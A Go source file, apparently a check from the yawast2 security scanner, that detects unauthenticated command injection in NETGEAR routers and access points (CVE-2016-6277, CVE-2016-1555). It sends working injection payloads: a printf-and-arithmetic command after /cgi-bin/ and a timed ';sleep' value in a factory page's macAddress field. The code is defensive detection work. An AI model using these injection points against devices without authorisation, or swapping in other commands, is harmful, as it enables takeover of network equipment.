package apps

import (
	"bytes"
	"context"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Netgear{}) }

const (
	ruleNetgearCGI   = "app.netgear.cve-2016-6277"
	ruleNetgearBoard = "app.netgear.cve-2016-1555"
)

var (
	// netgearRealm is the sign-in of NETGEAR's routers, naming the model.
	netgearRealm = regexp.MustCompile(`(?i)Basic realm="(NETGEAR [^"]+)"`)
	netgearTitle = regexp.MustCompile(`(?i)<title>\s*NETGEAR[^<]*</title>`)
)

// netgearPrintf starts the probe of CVE-2016-6277. The command's output is
// the whole answer, so it prints a status line first. Only the last
// command's output comes back, and the path ends at a slash: one printf,
// with the slash and the spaces in octal.
const netgearPrintf = `/cgi-bin/;printf${IFS}HTTP\\0571.0\\040200\\040OK\\n\\n`

// Netgear checks NETGEAR's routers and access points for commands run
// before any sign-in:
//
//   - CVE-2016-6277 (R6250, R6400, R7000, R8000 and others): what follows
//     /cgi-bin/ in the path goes into a shell command, whose output is the
//     answer. The probe has it print the sum of two random numbers: the
//     sum shows a shell ran it (certain).
//   - CVE-2016-1555 (WN604, WNAP210v2, WNAP320, WNDAP350, WNDAP360 and
//     others): boardDataWW.php, a page for the factory, puts macAddress in
//     a command. The value needs 12 hex digits in it, but the command
//     writes a MAC address given alone to the device, and renames the
//     access point when it succeeds. So the probe's value starts with the
//     separator (nothing is written), sleeps, and fails; the digits are in
//     a shell comment. Timed.
//
// Validated on the R7000 1.0.7.2 and the WNAP320 2.0.3 and 3.0.5.0 (fixed)
// in test/labs/firmware.
type Netgear struct{}

func (Netgear) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.netgear",
		Name: "NETGEAR router and access point command injection (CVE-2016-6277, CVE-2016-1555)",
		Description: "On NETGEAR routers, has a command after /cgi-bin/; print the sum of two random numbers. On its " +
			"access points, puts a sleep in the factory page's macAddress, timed, in a value that writes nothing to the device.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "netgear", "device", "cmdi", "rce"},
		Rules:         []string{ruleNetgearCGI, ruleNetgearBoard},
	}
}

func (Netgear) Run(ctx context.Context, env *engine.Env) error {
	model, router := pageHeader(env, "WWW-Authenticate", netgearRealm)
	titled := false
	for _, ex := range pages(env) {
		titled = titled || (isHTML(ex) && netgearTitle.Match(ex.Body))
	}
	if !router && !titled {
		return nil
	}
	netgearCGI(ctx, env, model)
	if titled {
		netgearBoard(ctx, env)
	}
	return nil
}

func netgearCGI(ctx context.Context, env *engine.Env, model string) {
	try := func() (path, sum string, ev *finding.Evidence) {
		prefix := "yw" + strings.ToLower(inject.Letters(4))
		x, y := inject.Number(100000, 499999), inject.Number(100000, 499999)
		path = netgearPrintf + prefix + "$((" + strconv.Itoa(x) + "+" + strconv.Itoa(y) + `))\\n`
		sum = prefix + strconv.Itoa(x+y)
		req, err := rawRequest(ctx, env, http.MethodGet, path, "")
		if err != nil {
			return path, sum, nil
		}
		ex, err := env.HTTP.Do(req)
		if err != nil || !bytes.Contains(ex.Body, []byte(sum)) {
			return path, sum, nil
		}
		e := ex.Evidence()
		return path, sum, &e
	}
	if _, _, ev := try(); ev == nil {
		return
	}
	path, sum, ev := try() // again, with other numbers
	if ev == nil {
		return
	}
	ev.Payload, ev.Highlight = path, sum
	ev.Data = map[string]string{"shown": "the command after /cgi-bin/; answered " + sum + ", the sum of the numbers in it, twice: a shell ran it"}
	if model != "" {
		ev.Data["model"] = model
	}
	env.Emit(finding.Finding{RuleID: ruleNetgearCGI, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: env.Target.ResolveReference(&url.URL{Path: "/cgi-bin/"}).String(), Method: http.MethodGet,
			Parameter: "path", ParameterIn: "path"}, Evidence: *ev})
}

func netgearBoard(ctx context.Context, env *engine.Env) {
	for _, page := range []string{"/boardDataWW.php", "/boardDataNA.php"} {
		u := env.Target.ResolveReference(&url.URL{Path: page}).String()
		form, err := env.HTTP.Get(ctx, u)
		// Fixed, it's a redirect to the sign-in.
		if err != nil || form.Response.StatusCode != http.StatusOK || !bytes.Contains(form.Body, []byte(`name="macAddress"`)) {
			continue
		}
		mac := func(secs int) string { return ";sleep " + strconv.Itoa(secs) + ";false #112233445566" }
		res, ex := sleptFor(ctx, env, func(ctx context.Context, secs int) (*http.Request, error) {
			req, err := http.NewRequestWithContext(ctx, http.MethodPost, u, strings.NewReader(
				url.Values{"macAddress": {mac(secs)}, "reginfo": {"0"}, "writeData": {"Submit"}}.Encode()))
			if err != nil {
				return nil, err
			}
			req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
			return req, nil
		})
		if res != nil {
			emitSlept(env, ruleNetgearBoard, "the factory page's macAddress", mac(res.Seconds),
				finding.Location{URL: u, Method: http.MethodPost, Parameter: "macAddress", ParameterIn: "body"}, res, ex, nil)
			return
		}
	}
}
